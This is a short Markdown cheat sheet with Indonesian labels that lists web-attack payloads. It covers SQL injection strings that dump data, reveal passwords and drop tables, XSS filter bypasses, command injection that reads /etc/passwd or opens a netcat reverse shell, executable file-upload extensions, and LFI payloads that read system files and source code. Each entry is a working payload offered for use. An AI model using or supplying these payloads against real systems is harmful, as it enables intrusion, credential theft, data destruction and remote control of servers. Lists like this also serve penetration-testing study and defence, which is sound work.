# 📋 Cheat Sheet — Payloads

## SQL Injection
| Payload | Fungsi |
|---------|--------|
| `' OR '1'='1` | Dump semua data |
| `' UNION SELECT 1,2,3#` | Cek kolom |
| `' UNION SELECT user,password FROM users#` | Bongkar password |
| `'; DROP TABLE users;#` | Hapus tabel (DESTRUKTIF!) |

## XSS
| Payload | Fungsi |
|---------|--------|
| `<script>alert(1)</script>` | Basic test |
| `<img src=x onerror=alert(1)>` | Bypass filter |
| `<svg onload=alert(1)>` | Bypass filter |
| `javascript:alert(1)` | URL-based XSS |

## Command Injection
| Payload | Fungsi |
|---------|--------|
| `; whoami` | Cek user |
| `; cat /etc/passwd` | List user |
| `| nc -e /bin/sh IP 4444` | Reverse shell |

## File Upload
| Extension | Bisa Execusi? |
|-----------|---------------|
| `.php` | ✅ Ya |
| `.phtml` | ✅ Ya |
| `.php5` | ✅ Ya |
| `.jpg.php` | ✅ (double ext) |
| `.jpg` | ❌ Tidak |

## LFI
| Payload | Fungsi |
|---------|--------|
| `../../../../etc/passwd` | Baca file |
| `php://filter/convert.base64-encode/resource=index.php` | Baca source |
